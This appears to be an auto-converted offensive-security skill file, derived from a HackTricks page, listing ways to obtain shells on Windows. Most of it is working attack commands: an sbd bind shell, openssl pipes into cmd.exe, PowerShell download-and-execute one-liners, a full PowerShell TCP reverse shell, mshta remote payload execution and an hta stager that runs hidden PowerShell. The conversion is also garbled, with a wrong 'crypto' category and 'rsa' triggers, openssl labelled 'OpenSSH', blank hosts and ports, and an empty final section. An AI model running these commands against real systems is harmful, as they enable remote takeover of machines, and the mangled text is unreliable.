---
id: challenge-shells-windows-7657f7
name: Shells - Windows
description: The page lolbas-project.github.io is for Windows like https://gtfobins.github.io/ is for linux.\ Obviously, there aren't SUID files or sudo privileges in Windows, but it's useful to know how some binaries can be (ab)used to perform some kind of unexpected actions like execute arbitrary code.
category: crypto
triggers: [shells - windows, rsa, unknown, shells, windows]
tools: [netcat, python, file, openssl]
artifacts: [.pem]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: shishirsub10-hacktricks-db51a601485a
source_type: challenge
version: 1.0.0
level: technique
depends_on: [crypto-category-overview]
references: [skill:crypto-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
optional_tools: [impacket]
---
# Shells - Windows

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `shishirsub10-hacktricks-db51a601485a.json` (`TECH-39E3687380B10531`)
**Source validation:** `imported`

## When to use

- Shells - Windows
- rsa
- Unknown

## Steps

### 1. SBD

sbd is a portable and secure Netcat alternative. It works on Unix-like systems and Win32. With features like strong encryption, program execution, customizable source ports, and continuous reconnection, sbd provides a versatile solution for TCP/IP communication. For Windows users, the sbd.exe version from the Kali Linux distribution can be used as a reliable replacement for Netcat.

**Expected:** # Victims machine sbd -l -p 4444 -e bash -v -n listening on port 4444 # Atackers sbd {target_ip} 4444 id uid=0(root) gid=0(root) groups=0(root)

### 2. OpenSSH

Attacker (Kali) Victim

```bash
openssl req -x509 -newkey rsa:4096 -keyout key.pem -out cert.pem -days 365 -nodes #Generate certificate
openssl s_server -quiet -key key.pem -cert cert.pem -port  #Here you will be able to introduce the commands
openssl s_server -quiet -key key.pem -cert cert.pem -port  #Here yo will be able to get the response
```

### 3. OpenSSH (command 2)

Attacker (Kali) Victim

```bash
#Linux
openssl s_client -quiet -connect :|/bin/bash|openssl s_client -quiet -connect :

#Windows
openssl.exe s_client -quiet -connect :|cmd.exe|openssl s_client -quiet -connect :
```

### 4. Powershell

Process performing network call: powershell.exe\ Payload written on disk: NO (_at least nowhere I could find using procmon !_) Process performing network call: svchost.exe\ Payload written on disk: WebDAV client local cache One liner: Get more info about different Powershell Shells at the end of this document

```bash
powershell -exec bypass -c "(New-Object Net.WebClient).Proxy.Credentials=[Net.CredentialCache]::DefaultNetworkCredentials;iwr('http://{target_ip}/shell.ps1')|iex"
powershell "IEX(New-Object Net.WebClient).downloadString('http://{target_ip}:8000/ipw.ps1')"
Start-Process -NoNewWindow powershell "IEX(New-Object Net.WebClient).downloadString('http://{target_ip}:8000/ipst.ps1')"
echo IEX(New-Object Net.WebClient).DownloadString('http://{target_ip}:8000/PowerUp.ps1') | powershell -noprofile
```

### 5. Powershell (command 2)

Process performing network call: powershell.exe\ Payload written on disk: NO (_at least nowhere I could find using procmon !_) Process performing network call: svchost.exe\ Payload written on disk: WebDAV client local cache One liner: Get more info about different Powershell Shells at the end of this document

```bash
powershell -exec bypass -f \\webdavserver\folder\payload.ps1
```

### 6. Powershell (command 3)

Process performing network call: powershell.exe\ Payload written on disk: NO (_at least nowhere I could find using procmon !_) Process performing network call: svchost.exe\ Payload written on disk: WebDAV client local cache One liner: Get more info about different Powershell Shells at the end of this document

```bash
$client = New-Object System.Net.Sockets.TCPClient("{target_ip}",80);$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2  = $sendback + "PS " + (pwd).Path + "> ";$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()
```

### 7. Mshta

From here

```bash
mshta vbscript:Close(Execute("GetObject(""script:http://webserver/payload.sct"")"))
```

### 8. Mshta (command 2)

From here

```bash
mshta http://webserver/payload.hta
```

### 9. Mshta (command 3)

From here

```bash
mshta \\webdavserver\folder\payload.hta
```

### 10. **Example of hta-psh reverse shell (use hta to download and execute PS backdoor)**

You can download & execute very easily a Koadic zombie using the stager hta Documented artifact: CreateObject("WscrIpt.SheLL").Run "powershell -ep bypass -w hidden IEX (New-ObjEct System.Net.Webclient).DownloadString('http://{target_ip}:8080/1.ps1')"

### 11. hta example

From here Documented artifact: var c = "cmd.exe /c calc.exe"; new ActiveXObject('WScript.Shell').Run(c); self.close();

### 12. **mshta - sct**

From here Documented artifact:

## Placeholders to review

`IEX`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
